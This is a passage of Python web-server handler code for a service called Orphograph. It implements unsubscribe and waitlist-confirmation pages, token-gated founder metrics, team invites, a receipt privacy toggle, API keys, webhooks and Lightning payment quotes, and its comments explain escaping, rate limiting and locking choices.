        e = (qs.get("e") or [""])[0].strip()
        if not e or not EMAIL_RE.match(e):
            return ""
        # Deliberately NO tighter than EMAIL_RE, the check every intake path
        # uses. An address we accepted and may mail must always be able to
        # unsubscribe (CAN-SPAM, RFC 8058); refusing odd-looking ones here
        # would strand exactly those. EMAIL_RE is only a shape check and does
        # admit markup characters, so every place this value is SHOWN escapes
        # it — that is the guard, not rejection.
        return e

    def _unsubscribe_page(self, status: int, title: str, heading: str,
                          meta: str, body_html: str) -> None:
        """One page shape for the confirm, done and could-not-record answers,
        of the unsubscribe link and of the waitlist confirmation link.
        Every value shown that came from the URL is escaped by the caller."""
        body = (
            "<!doctype html><html lang=\"en\"><head><meta charset=\"utf-8\">"
            f"<title>{title} — Orphograph</title>"
            "<meta name=\"viewport\" content=\"width=device-width,initial-scale=1\">"
            "<meta name=\"robots\" content=\"noindex\">"
            f"{_SITE_STYLESHEET_LINKS}</head><body class=\"orpho\">"
            "<main class=\"blog-post\"><article class=\"post-header\">"
            f"<h1>{heading}</h1>"
            # In the header, not .post-body: `.post-body p` out-specifies
            # `.muted`, and the error page places its muted line here too.
            f"<p class=\"post-meta muted\">{meta}</p>"
            f"</article><section class=\"post-body\">{body_html}"
            "<p><a href=\"/\">Back to Orphograph</a></p>"
            "</section></main></body></html>"
        ).encode("utf-8")
        self.send_response(status)
        self.send_header("Content-Type", "text/html; charset=utf-8")
        self.send_header("Content-Length", str(len(body)))
        # The page carries the recipient's address.
        self.send_header("Cache-Control", "no-store")
        _security_headers(self)
        self.end_headers()
        self.wfile.write(body)

    def _handle_unsubscribe_get(self) -> None:
        """Confirmation page for marketing-email unsubscribe. Writes nothing.

        Founder decision 2026-09-27: GET used to record the suppression, so a
        mail gateway or link scanner that fetched the link unsubscribed the
        recipient without them doing anything. The page now asks, and its
        button POSTs to this same URL. Mailbox providers' one-click POST
        (RFC 8058) is unchanged. The page is the same whether or not the
        address is already suppressed and never reads the ledger, so neither
        GET nor HEAD tells anyone whether its owner unsubscribed.
        """
        email = self._parse_unsub_email()
        if not email:
            self.send_error(400, "invalid email")
            return
        from html import escape as _h
        from urllib.parse import quote as _q
        action = _h("/api/unsubscribe?e=" + _q(email))
        self._unsubscribe_page(
            200, "Unsubscribe", "Unsubscribe from Orphograph email?",
            "One button below. Nothing changes until you press it.",
            # The address arrives in a URL anyone can craft. Escape on output.
            f"<p>This stops all marketing email to <strong>{_h(email)}</strong>. "
            "You will still receive <em>transactional</em> mail tied to actions "
            "you take on the site (receipts, sign-in links, pack codes).</p>"
            f"<form method=\"post\" action=\"{action}\">"
            "<input type=\"hidden\" name=\"via\" value=\"page\">"
            "<button type=\"submit\">Unsubscribe</button></form>")

    def _unsubscribe_done_page(self, email: str) -> None:
        from html import escape as _h
        self._unsubscribe_page(
            200, "Unsubscribed", "Done — you're unsubscribed.",
            "Unsubscribing cannot be undone from this page. If it was a "
            "mistake, write to hello@orphograph.com.",
            f"<p>We've removed <strong>{_h(email)}</strong> from all marketing "
            "email. You will still receive <em>transactional</em> mail "
            "tied to actions you take on the site (receipts, sign-in "
            "links, pack codes) — those are required by the service "
            "itself, not promotional.</p>"
            # One sentence whether or not the address was already there.
            "<p>Confirmed — this address is on the suppression list.</p>")

    def _waitlist_confirm_token(self) -> str:
        from urllib.parse import urlparse, parse_qs
        return (parse_qs(urlparse(self.path).query).get("token") or [""])[0]

    def _waitlist_confirm_refused(self) -> None:
        """One answer for every link that is not a live confirmation: forged,
        damaged, expired, or naming nothing this server sent. Nothing from the
        URL is shown, so nothing in it can be reflected."""
        self._unsubscribe_page(
            400, "Link not valid", "This confirmation link is not valid.",
            "Nothing was changed.",
            "<p>It may have expired (a link works for 24 hours) or been copied "
            "only in part. If it expired, signing up again on the site sends "
            "a fresh one.</p>")

    def _handle_waitlist_confirm_get(self) -> None:
        """The page the waitlist confirmation email links to. Writes nothing.

        Mail gateways and link scanners fetch the links in a message with GET,
        so following this one must not confirm anyone (the same reason the
        unsubscribe link only asks, 9A). The page has one button, which POSTs
        to this same URL. The token is checked for its signature and expiry
        only and never looked up, so the page is the same whether or not the
        address has already confirmed, and reading it touches no ledger.
        """
        token = self._waitlist_confirm_token()
        if newsletter.verify_confirm_token(token) is None:
            self._waitlist_confirm_refused()
            return
        from html import escape as _h
        from urllib.parse import quote as _q
        # A token that verified is base64url and one dot; quoted and escaped
        # anyway, as every value from the URL is.
        action = _h("/api/waitlist/confirm?token=" + _q(token))
        self._unsubscribe_page(
            200, "Confirm", "Confirm your Orphograph waitlist signup?",
            "One button below. Nothing changes until you press it.",
            "<p>Pressing it adds this address to the Orphograph mailing list "
            "for the updates you asked about. You can unsubscribe at any "
            "time.</p>"
            f"<form method=\"post\" action=\"{action}\">"
            "<button type=\"submit\">Confirm</button></form>")

    def _handle_waitlist_confirm_post(self) -> None:
        """The confirm page's button. Records the confirmation once.

        The same page answers a first press and a repeat, so pressing twice
        changes nothing and says nothing new. Only a first confirmation adds
        the contact to the mail audience (newsletter.add_confirmed_contact),
        and that runs after the answer, so a slow or failing audience call
        never changes it.
        """
        allowed, retry = _waitlist_confirm_limiter.check(
            f"waitlist-confirm:{self._client_key()}")
        if not allowed:
            self._drain_request_body()
            _send_rate_limited(self, int(retry) + 1, {"error": "too many requests"})
            return
        # The form has no fields; the token is in the query string.
        self._drain_request_body()
        try:
            outcome = newsletter.confirm(self._waitlist_confirm_token())
        except OSError:
            self._unsubscribe_page(
                503, "Not recorded", "We could not record this just now.",
                "Nothing was changed.",
                "<p>Please open the link again in a few minutes.</p>")
            return
        if outcome is None:
            self._waitlist_confirm_refused()
            return
        state, email, interest = outcome
        if state == "unsubscribed":
            # Unsubscribed after the confirmation email went out: nothing is
            # added, and the page says so (bundle review round 1).
            self._unsubscribe_page(
                200, "Not added", "This address is unsubscribed.",
                "Nothing was added.",
                "<p>It stays off our mail.</p>")
            return
        self._unsubscribe_page(
            200, "Confirmed", "Thanks, you're confirmed.",
            "This address is on the Orphograph mailing list.",
            "<p>We will write only about what you signed up for. You can "
            "unsubscribe at any time.</p>")
        if state == "confirmed":
            threading.Thread(target=newsletter.add_confirmed_contact,
                             args=(email, interest), name="waitlist-audience",
                             daemon=True).start()

    def _handle_payout_status(self) -> None:
        """JSON endpoint — founder-only view of hot BTC balance + sweep status.

        Gated by ORPHO_FOUNDER_TOKEN via header `X-Orpho-Founder`. Customers
        have no need to see this; exposing it publicly would leak the
        founder's revenue cadence to anyone who polls. If the token is unset,
        endpoint returns 404 (looks like the endpoint doesn't exist).
        """
        if payout_monitor is None:
            self.send_error(404, "not found")
            return
        if not self._founder_authorized():
            self.send_error(404, "not found")  # Lie about endpoint existence.
            return
        _json_response(self, 200, payout_monitor.payout_status())

    def _handle_founder_metrics(self) -> None:
        """JSON endpoint — founder-only revenue metrics (MRR, ARR, churn, LTV).

        Gated by ORPHO_FOUNDER_TOKEN via header `X-Orpho-Founder`. Returns:
        {
          "timestamp": "2026-05-14T...",
          "period_days": 90,
          "mrr": 1234.56,
          "arr": 14814.72,
          "churn_rate": 0.05,
          "customers": { "active": 12, "churned_this_month": 2, "total": 14 },
          "ltv": 15000.00
        }
        """
        if not self._founder_authorized():
            self.send_error(404, "not found")
            return
        # Import here to avoid circular dependency
        import analytics
        metrics = analytics.metrics(days_back=90)
        # Demand readout (2026-08-19). Revenue metrics answer "did anyone
        # pay"; this answers "did anyone ASK", which is the prior question
        # while external revenue is zero. An unreadable waitlist reports
        # UNAVAILABLE rather than zero -- a failed read must never render as
        # a measured absence of demand.
        try:
            import newsletter
            metrics["waitlist"] = newsletter.audience_snapshot()
        except Exception as e:  # noqa: BLE001 - readout must not 500 the page
            metrics["waitlist"] = {"error": f"unavailable: {e}"}
        _json_response(self, 200, metrics)

    def _handle_founder_customer_lookup(self) -> None:
        """JSON endpoint — founder-only customer lookup by email.

        Query params: ?email=buyer@example.com
        Returns customer profile: anchors, purchases, subscription, total spent.
        """
        if not self._founder_authorized():
            self.send_error(404, "not found")
            return

        # Parse email from query string
        from urllib.parse import urlparse, parse_qs
        parsed = urlparse(self.path)
        params = parse_qs(parsed.query)
        email = (params.get("email") or [""])[0].strip()

        if not email:
            _json_response(self, 400, {"error": "email param required"})
            return

        # Import here to avoid circular dependency
        import support_tools
        customer = support_tools.lookup_customer(email)
        if not customer:
            _json_response(self, 404, {"error": "customer not found"})
            return
        _json_response(self, 200, customer)

    def _handle_team_create(self) -> None:
        email = self._session_email()
        if not email:
            _json_response(self, 401, {"error": "not authenticated"})
            return
        if not subscriptions.is_active(email):
            _json_response(self, 402, {"error": "creating a team requires an active subscription"})
            return
        length = _read_content_length(self)
        if length <= 0 or length > MAX_BODY_BYTES:
            _json_response(self, 400, {"error": "invalid body size"})
            return
        try:
            payload = json.loads(self.rfile.read(length).decode("utf-8"))
        except (ValueError, RecursionError):
            _json_response(self, 400, {"error": "body must be JSON"})
            return
        if not isinstance(payload, dict):
            _json_response(self, 400, {"error": "body must be JSON"})
            return
        wrong = _wrong_type_field(payload, "team_name")
        if wrong:
            _json_response(self, 400, {"error": f"{wrong} must be a string"})
            return
        name = _json_str(payload, "team_name").strip()[:80]
        try:
            team_id = teams.create_team(email, name or "My Team")
        except ValueError as e:
            _json_response(self, 400, {"error": str(e)})
            return
        _json_response(self, 200, {"ok": True, "team_id": team_id})

    def _handle_team_invite(self) -> None:
        email = self._session_email()
        if not email:
            _json_response(self, 401, {"error": "not authenticated"})
            return
        # Body may be empty; we don't need anything from it. Drained before
        # any answer, so a refusal leaves the connection as clean as a 200.
        length = _read_content_length(self)
        if 0 < length <= MAX_BODY_BYTES:
            try:
                self.rfile.read(length)
            except OSError:
                pass
        t = teams.team_for_member(email)
        if not teams.is_owner(t, email):
            _json_response(self, 403, {"error": "only the team owner can issue invites"})
            return
        if not subscriptions.is_active(email):
            _json_response(self, 402, {"error": "active subscription required to issue invites"})
            return
        try:
            issued = teams.issue_invite(t["team_id"], email)
        except teams.InviteLimitReached as e:
            _json_response(self, 409, {"error": str(e)})
            return
        if not issued:
            _json_response(self, 500, {"error": "could not issue invite"})
            return
        code = issued["invite_code"]
        site = os.environ.get("SITE_URL", "").rstrip("/")
        share_url = f"{site}/team/join?code={code}" if site else f"/team/join?code={code}"
        days = teams.INVITE_TTL_SECONDS // 86400
        _json_response(self, 200, {
            "ok": True,
            "invite_code": code,
            "share_url": share_url,
            # The instant redeem enforces, read from the row just written.
            "expires_at": datetime.fromtimestamp(issued["expires_at"], timezone.utc)
                                  .isoformat(timespec="seconds"),
            "note": f"Single-use, expires in {days} days. Share with the person you want to add.",
        })

    def _handle_team_redeem(self) -> None:
        email = self._session_email()
        if not email:
            _json_response(self, 401, {"error": "not authenticated"})
            return
        length = _read_content_length(self)
        if length <= 0 or length > MAX_BODY_BYTES:
            _json_response(self, 400, {"error": "invalid body size"})
            return
        try:
            payload = json.loads(self.rfile.read(length).decode("utf-8"))
        except (ValueError, RecursionError):
            _json_response(self, 400, {"error": "body must be JSON"})
            return
        if not isinstance(payload, dict):
            _json_response(self, 400, {"error": "body must be JSON"})
            return
        wrong = _wrong_type_field(payload, "invite_code")
        if wrong:
            _json_response(self, 400, {"error": f"{wrong} must be a string"})
            return
        code = _json_str(payload, "invite_code").strip()
        result = teams.redeem_invite_code(code, email)
        status = 200 if result.get("ok") else 400
        _json_response(self, status, result)

    def _handle_team_remove(self) -> None:
        email = self._session_email()
        if not email:
            _json_response(self, 401, {"error": "not authenticated"})
            return
        t = teams.team_for_member(email)
        if not teams.is_owner(t, email):
            _json_response(self, 403, {"error": "only the team owner can remove members"})
            return
        length = _read_content_length(self)
        if length <= 0 or length > MAX_BODY_BYTES:
            _json_response(self, 400, {"error": "invalid body size"})
            return
        try:
            payload = json.loads(self.rfile.read(length).decode("utf-8"))
        except (ValueError, RecursionError):
            _json_response(self, 400, {"error": "body must be JSON"})
            return
        if not isinstance(payload, dict):
            _json_response(self, 400, {"error": "body must be JSON"})
            return
        wrong = _wrong_type_field(payload, "member_email")
        if wrong:
            _json_response(self, 400, {"error": f"{wrong} must be a string"})
            return
        # Not lowercased here: remove_member folds both sides itself, and
        # str.lower() would turn a U+212A KELVIN SIGN spelling into another
        # member's plain-"k" address.
        member_email = _json_str(payload, "member_email").strip()
        if not member_email:
            _json_response(self, 400, {"error": "member_email required"})
            return
        ok = teams.remove_member(t["team_id"], email, member_email)
        _json_response(self, 200, {"ok": ok})

    def _handle_team_leave(self) -> None:
        email = self._session_email()
        if not email:
            _json_response(self, 401, {"error": "not authenticated"})
            return
        # Drain body (may be empty)
        length = _read_content_length(self)
        if 0 < length <= MAX_BODY_BYTES:
            try:
                self.rfile.read(length)
            except OSError:
                pass
        ok = teams.leave_team(email)
        _json_response(self, 200, {"ok": ok})

    def _handle_toggle_receipt_privacy(self) -> None:
        """POST /api/me/receipt/<id>/privacy — toggle private flag.

        Owner-only: requires session cookie matching the receipt owner_id.
        Body: { "private": true | false }
        """
        email = self._session_email()
        if not email:
            _json_response(self, 401, {"error": "not authenticated"})
            return
        if not subscriptions.is_active(email):
            _json_response(self, 402, {"error": "private receipts require an active subscription"})
            return
        # Extract receipt id from path /api/me/receipt/<id>/privacy
        prefix = "/api/me/receipt/"
        suffix = "/privacy"
        if not (self.path.startswith(prefix) and self.path.endswith(suffix)):
            self.send_error(404)
            return
        rid = self.path[len(prefix):-len(suffix)]
        if not RECEIPT_ID_RE.match(rid):
            _json_response(self, 400, {"error": "invalid receipt id"})
            return
        length = _read_content_length(self)
        if length <= 0 or length > MAX_BODY_BYTES:
            _json_response(self, 400, {"error": "invalid body size"})
            return
        try:
            payload = json.loads(self.rfile.read(length).decode("utf-8"))
        except (ValueError, RecursionError):
            _json_response(self, 400, {"error": "body must be JSON"})
            return
        if not isinstance(payload, dict):
            _json_response(self, 400, {"error": "body must be JSON"})
            return
        # JSON true or false only; an absent key keeps the old default (public).
        # This was bool(payload.get("private")), so the STRING "false" — and
        # "0", "no" — made the receipt private and its public verify URL
        # started answering 404. null is refused too: it says neither.
        want_private = payload.get("private", False)
        if not isinstance(want_private, bool):
            _json_response(self, 400, {"error": "private must be true or false"})
            return
        # Load receipt + verify ownership
        rfile = engine.RECEIPTS_DIR / rid / "receipt.json"
        if not rfile.exists():
            _json_response(self, 404, {"error": "receipt not found"})
            return
        # Ownership first, without the lock: waiting on the lock first told a
        # stranger a busy receipt exists (503 where it is otherwise 404), and
        # created lock files in other accounts' receipt dirs (bundle review
        # round 2). The locked step re-reads and re-checks it.
        try:
            unlocked_rec = json.loads(rfile.read_text())
        except (OSError, json.JSONDecodeError):
            _json_response(self, 500, {"error": "could not read receipt"})
            return
        if not _receipt_belongs_to(unlocked_rec, email):
            _json_response(self, 404, {"error": "receipt not found"})
            return
        # The read-modify-write runs under the receipt's .upgrade.lock, the
        # lock the upgrade worker holds across its read, the calendar
        # round-trips and its write (now also the notify_email cleanup).
        # Without it a toggle landing inside that window was written over and
        # undone (bundle review round 1). The worker can hold the lock for a
        # network round-trip, so the wait is bounded: a busy receipt answers
        # 503 (retry) instead of tying up this thread.
        from contextlib import ExitStack
        from file_lock import try_locked
        deadline = time.monotonic() + PRIVACY_TOGGLE_LOCK_WAIT_SEC
        while True:
            with ExitStack() as stack:
                # Opening the lock file can fail (a directory the server cannot
                # create a file in); that raised out of the handler and the
                # client got no answer at all (bundle review round 2).
                try:
                    held = stack.enter_context(try_locked(rfile.parent / ".upgrade.lock"))
                except OSError:
                    _json_response(self, 500, {"error": "could not update receipt"})
                    return
                if held is not None:
                    self._toggle_receipt_privacy_locked(rfile, rid, email, want_private)
                    return
            if time.monotonic() >= deadline:
                _json_response(self, 503, {"error": "receipt is being updated; retry shortly"})
                return
            time.sleep(0.05)

    def _toggle_receipt_privacy_locked(self, rfile: Path, rid: str, email: str,
                                       want_private: bool) -> None:
        """The privacy toggle's read-modify-write. Caller holds the receipt's
        .upgrade.lock."""
        try:
            rec = json.loads(rfile.read_text())
        except (OSError, json.JSONDecodeError):
            _json_response(self, 500, {"error": "could not read receipt"})
            return
        viewer_id = auth.email_id(email)
        # Ownership covers API-key-anchored receipts too — they are the
        # customer's own. This used to compare against sub:<id> alone, so a
        # subscriber who anchored through the API was told their own receipt
        # did not exist. 404 (not 403) is deliberate: it still refuses to
        # reveal whether a receipt exists for a DIFFERENT owner.
        if not _receipt_belongs_to(rec, email):
            _json_response(self, 404, {"error": "receipt not found"})
            return
        # Preserve the proven account association before clearing a legacy
        # private owner. Privacy changes must never erase account ownership.
        rec.setdefault("account_id", viewer_id)
        rec["private"] = want_private
        rec["owner_id"] = viewer_id if want_private else None
        # Atomic write: a crash mid-write_text would leave a truncated
        # receipt.json and permanently corrupt the user's verifiable proof.
        # Write to a sibling tmp file, then os.replace (POSIX-atomic rename).
        tmp = rfile.with_suffix(rfile.suffix + ".tmp")
        try:
            tmp.write_text(json.dumps(rec, indent=2))
            os.replace(tmp, rfile)
        except OSError as e:
            sys.stderr.write(f"[privacy-toggle] atomic write failed for {rfile}: {e}\n")
            try:
                tmp.unlink(missing_ok=True)
            except OSError:
                pass
            _json_response(self, 500, {"error": "could not update receipt"})
            return
        _json_response(self, 200, {
            "ok": True,
            "receipt_id": rid,
            "private": want_private,
        })

    def _handle_founder_admin_toggles(self) -> None:
        """JSON endpoint — view/manage operational admin toggles.

        GET: returns current toggle state (founder-only, token-gated)
        Response: {
          "maintenance_mode": bool,
          "checkout_disabled": bool,
          "anchoring_disabled": bool,
          "timestamp": "2026-05-15T..."
        }
        """
        if not self._founder_authorized():
            self.send_error(404, "not found")
            return

        _json_response(self, 200, {
            "maintenance_mode": ORPHO_MAINTENANCE_MODE,
            "checkout_disabled": ORPHO_DISABLE_CHECKOUT,
            "anchoring_disabled": ORPHO_DISABLE_ANCHORING,
            "timestamp": datetime.now(timezone.utc).isoformat() + "Z",
            "notice": "Toggles are controlled by environment variables. SSH into the server to change them: fly ssh console, then 'fly secrets set ORPHO_MAINTENANCE_MODE=1'",
        })

    def _handle_founder_morning_summary(self) -> None:
        """JSON endpoint — single-call snapshot for the login-trigger morning-check script.

        Gated by ORPHO_FOUNDER_TOKEN via header X-Orpho-Founder. Aggregates the
        three pieces of state the founder asked to see on every login:
          1. Website health (counts, ledger_bytes, uptime, last-anchor age)
          2. Paying customers (MRR, active count, churned-this-month)
          3. Customer feedback (pending refund requests, recent support events)
        """
        if not self._founder_authorized():
            self.send_error(404, "not found")
            return

        now_utc = datetime.now(timezone.utc)
        today_iso = now_utc.date().isoformat()

        # 1. Health snapshot
        try:
            import health as _health
            hs = _health.snapshot()
        except Exception as e:  # noqa: BLE001
            hs = {"error": f"{type(e).__name__}"}

        # 2. Revenue snapshot
        try:
            import analytics as _analytics
            metrics = _analytics.metrics(days_back=30)
        except Exception as e:  # noqa: BLE001
            metrics = {"error": f"{type(e).__name__}"}

        # 3. Feedback / inbox snapshot — count pending refund_requests + recent events
        feedback = {"refund_requests_pending": 0, "refund_requests_today": 0,
                    "recent_events_24h": 0}
        try:
            ledger_path = Path(os.environ.get(
                "ORPHO_REFUND_LEDGER",
                str(DATA_DIR / "refund_requests.jsonl"),
            ))
            if ledger_path.exists():
                pending = 0
                today_n = 0
                with ledger_path.open() as f:
                    for line in f:
                        line = line.strip()
                        if not line:
                            continue
                        try:
                            rec = json.loads(line)
                        except json.JSONDecodeError:
                            continue
                        pending += 1
                        if str(rec.get("ts", "")).startswith(today_iso):
                            today_n += 1
                feedback["refund_requests_pending"] = pending
                feedback["refund_requests_today"] = today_n
        except OSError:
            pass

        try:
            # The ledger the collector writes (DATA_DIR; /app/data in production,
            # where ROOT/data is the same directory).
            events_path = FUNNEL_EVENTS_PATH
            if events_path.exists():
                cutoff = now_utc - timedelta(hours=24)
                n = 0
                # Read only the last 64 KiB: a magnitude estimate, not a full
                # scan. The ledger is capped and compacted by analytics, which
                # replaces it whole, so this unlocked read sees a complete file.
                with events_path.open("rb") as f:
                    f.seek(0, 2)
                    end = f.tell()
                    f.seek(max(0, end - 65536))
                    tail = f.read().decode("utf-8", errors="ignore")
                for line in tail.splitlines():
                    line = line.strip()
                    if not line:
                        continue
                    try:
                        rec = json.loads(line)
                    except json.JSONDecodeError:
                        continue
                    ts = rec.get("ts") or rec.get("timestamp")
                    if not ts:
                        continue
                    try:
                        when = datetime.fromisoformat(str(ts).replace("Z", "+00:00"))
                    except ValueError:
                        continue
                    if when >= cutoff:
                        n += 1
                feedback["recent_events_24h"] = n
        except OSError:
            pass

        _json_response(self, 200, {
            "timestamp": now_utc.isoformat() + "Z",
            "health": hs,
            "revenue": metrics,
            "feedback": feedback,
        })

    def _handle_founder_funnel(self) -> None:
        """JSON funnel rollup from data/events.jsonl.

        Gated by ORPHO_FOUNDER_TOKEN via header X-Orpho-Founder. Returns
        per-day event counts for the 4 funnel events, conversion rates
        between adjacent stages, and a 30-day rolling total.
        """
        if not self._founder_authorized():
            self.send_error(404, "not found")
            return

        # Same pure parser as the weekly digest, with exact UTC half-open
        # bounds and compaction metadata from this read (not a second read).
        import funnel_rollup
        now_utc = datetime.now(timezone.utc)
        cutoff = now_utc - timedelta(days=30)
        totals, per_day, scanned, marker = funnel_rollup.rollup(
            FUNNEL_EVENTS_PATH, now_utc, 30)
        source_available = scanned is not None
        window_complete = source_available and funnel_rollup.window_complete(marker, cutoff)

        # NOTHING OBSERVED IS NOT ZERO PERCENT. A rate whose denominator is 0
        # used to render as 0.0, which a founder reads as "nobody converted" —
        # a measurement — when the truth is "nothing was measured". The two
        # are opposite signals: the first says the funnel is broken, the second
        # says the instrument is. Return null plus a reason instead, and say
        # which rates could not be computed.
        #
        # Keep legacy paid-rate keys null until separate processor evidence
        # can be joined to the correct checkout. Browser returns cannot supply it.
        unmeasured: dict[str, str] = {
            name: "no verified payment join (browser return events are not payments), so this is not 0%"
            for name in ("checkout_to_paid", "visible_to_paid")
        }

        def _rate(name: str, num: int, den: int, den_event: str):
            if not window_complete:
                reason = ("source unavailable" if not source_available
                          else "window incomplete after ledger compaction")
                unmeasured[name] = reason + ", so this is not 0%"
                return None
            if den:
                return round(100.0 * num / den, 1)
            unmeasured[name] = (
                f"no {den_event} events in the window — nothing to measure "
                f"against, so this is not 0%"
            )
            return None

        rates_30d = {
            "visible_to_anchored": _rate(
                "visible_to_anchored", totals["file_anchored"],
                totals["drop_zone_visible"], "drop_zone_visible"),
            "anchored_to_checkout": _rate(
                "anchored_to_checkout", totals["checkout_clicked"],
                totals["file_anchored"], "file_anchored"),
            "checkout_to_paid": None,
            "visible_to_paid": None,
        }

        days_sorted = sorted(per_day.keys(), reverse=True)
        series = [{"date": d, **per_day[d]} for d in days_sorted]

        # Keep a non-2xx status on unavailable data so a cached old dashboard
        # (which coerced missing counts to zeros) cannot display fake totals.
        _json_response(self, 200 if source_available else 503, {
            "timestamp": now_utc.isoformat().replace("+00:00", "Z"),
            "totals_30d": (totals if source_available else
                           dict.fromkeys(funnel_rollup.FUNNEL_EVENTS)),
            "rates_30d_pct": rates_30d,
            "unmeasured_reason": unmeasured,
            "events_scanned": (scanned - (1 if marker else 0)
                               if source_available else None),
            "source_available": source_available,
            "window_complete": window_complete,
            "ledger_compacted": marker,
            "series_by_day": series if source_available else [],
        })

    def _handle_unsubscribe_post(self) -> None:
        """RFC 8058 one-click POST endpoint.

        Gmail / Yahoo / Microsoft bulk-sender programs require this exact
        path: POST with List-Unsubscribe-Post: List-Unsubscribe=One-Click.
        Body may be form-encoded or empty.
        """
        email = self._parse_unsub_email()
        if not email:
            _json_response(self, 400, {"error": "invalid email"})
            return
        allowed, retry = _unsub_post_limiter.check(
            f"unsub-post:{self._client_key()}:{fold_email(email)}")
        if not allowed:
            # Before any write. The address already has the rows this burst
            # wrote, so it is suppressed; the answer says retry, never "done",
            # because a burst that failed to write (a full volume) lands here too.
            self._drain_request_body()
            _send_rate_limited(self, int(retry) + 1, {"error": "too many requests"})
            return
        # Drain body without reading large payloads. The address is always
        # the query string's; the body only says whether our confirm page sent
        # it (`via=page`), which decides the answer's shape, never whose
        # address is unsubscribed.
        length = _read_content_length(self)
        raw = b""
        if 0 < length <= 4096:
            try:
                raw = self.rfile.read(length)
            except OSError:
                pass
        from urllib.parse import parse_qs
        from_page = parse_qs(raw.decode("latin-1")).get("via") == ["page"]
        try:
            # reappend: add() answered an address already suppressed without
            # writing, so when the ledger could not take a row (a full
            # volume) it got 200 where a new one got 503, which told anyone
            # who had unsubscribed. Now the address's row is appended whether
            # or not one is there (any row suppresses), so both make the same
            # write and are refused alike. The ledger is only appended to.
            # ensure_writable is from before that, when only the new address
            # opened the ledger; add() now opens it for both.
            unsubscribe.ensure_writable()
            unsubscribe.add(email, source="page_post" if from_page else "link_post",
                            reappend=True)
        except unsubscribe.SuppressionUnavailable:
            if from_page:
                self._unsubscribe_page(
                    503, "Not recorded", "We could not record this just now.",
                    "Nothing was changed.",
                    "<p>Please try the link again in a few minutes.</p>")
                return
            # A mailbox provider's one-click POST must get an answer it can
            # retry on, never a dropped connection read as success or failure
            # at the provider's discretion.
            _json_response(self, 503, {"error": "suppression ledger unavailable; retry"})
            return
        if from_page:
            self._unsubscribe_done_page(email)
            return
        _json_response(self, 200, {"ok": True})

    def _handle_issue_api_key(self) -> None:
        email = self._session_email()
        if not email:
            _json_response(self, 401, {"error": "not authenticated"})
            return
        if not subscriptions.is_active(email):
            _json_response(self, 402, {"error": "API access requires an active subscription"})
            return
        allowed, retry_after = _api_key_issue_limiter.check(f"apikey-issue:{fold_email(email)}")
        if not allowed:
            _send_rate_limited(self, int(retry_after) + 1, {
                "error": "too many new keys; try again later",
                "retry_after_seconds": int(retry_after) + 1,
            })
            return
        key = api_keys.issue(email)
        _json_response(self, 200, {
            "ok": True,
            "api_key": key,
            "message": "Save this key now — we cannot show it again. Any previous key has been revoked.",
        })

    def _handle_revoke_api_key(self) -> None:
        email = self._session_email()
        if not email:
            _json_response(self, 401, {"error": "not authenticated"})
            return
        revoked = api_keys.revoke(email)
        _json_response(self, 200, {"ok": True, "revoked": revoked})

    def _handle_webhook_register(self) -> None:
        email = self._session_email()
        if not email:
            _json_response(self, 401, {"error": "not authenticated"})
            return
        # Subscriber-tier benefit: webhooks ride on the same gate as
        # private receipts and API keys. Free tier cannot register.
        if not _subscription_active_for(email):
            _json_response(self, 402, {"error": "webhooks require an active subscription"})
            return
        length = _read_content_length(self)
        if length <= 0 or length > MAX_BODY_BYTES:
            _json_response(self, 400, {"error": "invalid body size"})
            return
        try:
            payload = json.loads(self.rfile.read(length).decode("utf-8"))
        except (ValueError, RecursionError):
            _json_response(self, 400, {"error": "body must be JSON"})
            return
        if not isinstance(payload, dict):
            _json_response(self, 400, {"error": "body must be JSON"})
            return
        wrong = _wrong_type_field(payload, "url")
        if wrong:
            _json_response(self, 400, {"error": f"{wrong} must be a string"})
            return
        url = _json_str(payload, "url").strip()
        result = webhooks.register(email=email, url=url)
        if not result.get("ok"):
            _json_response(self, 400, {"error": result.get("reason", "register_failed")})
            return
        # The secret is returned ONCE here; clients must persist it.
        _json_response(self, 200, result)

    def _handle_ln_quote(self) -> None:
        """L402 quote: mint an invoice + macaroon for one pay-per-anchor.

        Proactive form of the 402 challenge — an agent can fetch payment
        terms before burning a free-tier slot. Reached only while the rail
        is armed: retired (lightning.LIGHTNING_RETIRED), do_POST answers 410
        before this runs. Armed, it is 503 until a Lightning backend is set.
        """
        if not lightning.configured():
            _json_response(self, 503, {
                "error": "lightning payments not configured",
                "hint": "card packs and subscriptions remain available"})
            return
        # Every quote is an upstream invoice at the Lightning backend; the
        # same per-client budget as the anchor challenge (_ln_invoice_limiter).
        allowed, retry_after = _ln_invoice_limiter.check(f"ln-invoice:{self._client_key()}")
        if not allowed:
            retry = int(retry_after) + 1
            _send_rate_limited(self, retry, {"error": "too many invoice requests",
                                             "retry_after_seconds": retry})
            return
        ok, inv = lightning.create_invoice(lightning.PRICE_SATS,
                                           "orphograph anchor")
        if not ok:
            # The backend's own words (HTTP status line, connection error,
            # sometimes wallet details) go to the log only.
            sys.stderr.write(f"[ln] invoice creation failed (quote): {inv}\n")
            _json_response(self, 503, {"error": "invoice creation failed",
                                       "hint": "try again shortly"})
            return
        macaroon = lightning.mint_macaroon(inv["payment_hash"], lightning.PRICE_SATS)
        _json_response(self, 200, {
            "price_sats": lightning.PRICE_SATS,
            "invoice": inv["bolt11"],
            "macaroon": macaroon,
            "expires_in_seconds": lightning.MACAROON_TTL_SEC,
            "how": "pay the invoice, then POST /api/anchor with "
                   "Authorization: L402 <macaroon>:<preimage_hex>",
            "scope": "one anchor per payment; the receipt then verifies "
                     "independently of Orphograph forever",
        })

    def _handle_anchor_folder(self) -> None:
        """POST /api/anchor_folder, one request in flight per client address."""
        # Before the in-flight slot: a refused request must not hold it.
        if self._refuse_retired_l402(MAX_FOLDER_MANIFEST_BYTES):
            return
        key = self._client_key()
        with _folder_in_flight_lock:
            busy = key in _folder_in_flight
            if not busy:
                _folder_in_flight.add(key)
        if busy:
            _send_rate_limited(self, 5, {
                "error": "a folder anchor from this address is already in progress",
                "detail": "Send folder manifests one at a time. Nothing was charged.",
                "retry_after_seconds": 5,
            })
            return
        try:
            self._anchor_folder_one()
        finally:
            with _folder_in_flight_lock:
                _folder_in_flight.discard(key)

    def _anchor_folder_one(self) -> None:
        """Anchor a folder-Merkle root.

        Body: { manifest: <orphograph-merkle-v1-rfc6962 manifest>, client_label? }
        The server reconstructs the tree from the supplied manifest, verifies
        the recomputed root matches manifest.root_hex, then submits the root
        to OpenTimestamps via the existing single-hash anchoring path. The
        manifest is persisted alongside the receipt under
        ``RECEIPTS_DIR/<rid>/manifest.json`` so inclusion proofs can be
        served later without rebuilding from the original folder.
        """
        if ORPHO_DISABLE_ANCHORING:
